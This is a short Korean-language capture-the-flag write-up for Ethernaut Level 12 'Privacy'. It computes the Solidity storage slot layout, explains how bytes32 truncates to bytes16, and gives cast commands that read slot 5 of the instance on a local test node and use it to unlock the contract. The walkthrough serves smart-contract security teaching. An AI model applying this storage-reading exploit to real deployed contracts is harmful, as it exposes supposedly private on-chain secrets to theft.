# Ethernaut Level 12: Privacy

> 한 줄 요약: **`private`은 숨기는 게 아니다. 슬롯 번호만 계산하면 누구나 읽는다.** (Vault 심화)

## 목표
`locked`를 `false`로. 열쇠는 `bytes16(data[2])`

## 슬롯 계산
규칙: ① 위에서부터 순서대로 ② 한 슬롯 32바이트, 작은 변수는 이웃끼리 한 칸에 ③ 고정 배열은 새 칸에서 시작

| 변수 | 크기 | 슬롯 |
|---|---|---|
| `locked` | 1 | 0 |
| `ID` (uint256) | 32 | 1 (0번에 자리가 부족) |
| `flattening`, `denomination`, `awkwardness` | 1+1+2 | 2 |
| `data[0]`, `data[1]`, `data[2]` | 32씩 | 3, 4, **5** |

확인: `forge inspect Privacy storageLayout`

## bytes32 → bytes16: 어디가 잘리나
| 변환 | 남는 쪽 | 버려지는 쪽 |
|---|---|---|
| `bytes32` → `bytes16` | **앞** | 뒤 |
| `uint256` → `uint64` | **뒤** | 앞 |

16진수 두 글자 = 1바이트 → `bytes16` = 32글자 (`0x`까지 34글자)

## 풀이 (공격 컨트랙트 없이 cast만)
```bash
cast storage <인스턴스> 5 --rpc-url http://127.0.0.1:8545 | cut -c1-34
cast send <인스턴스> "unlock(bytes16)" <열쇠> --rpc-url http://127.0.0.1:8545 --unlocked --from 0xf39F...2266
cast call <인스턴스> "locked()(bool)" --rpc-url http://127.0.0.1:8545   # false
```
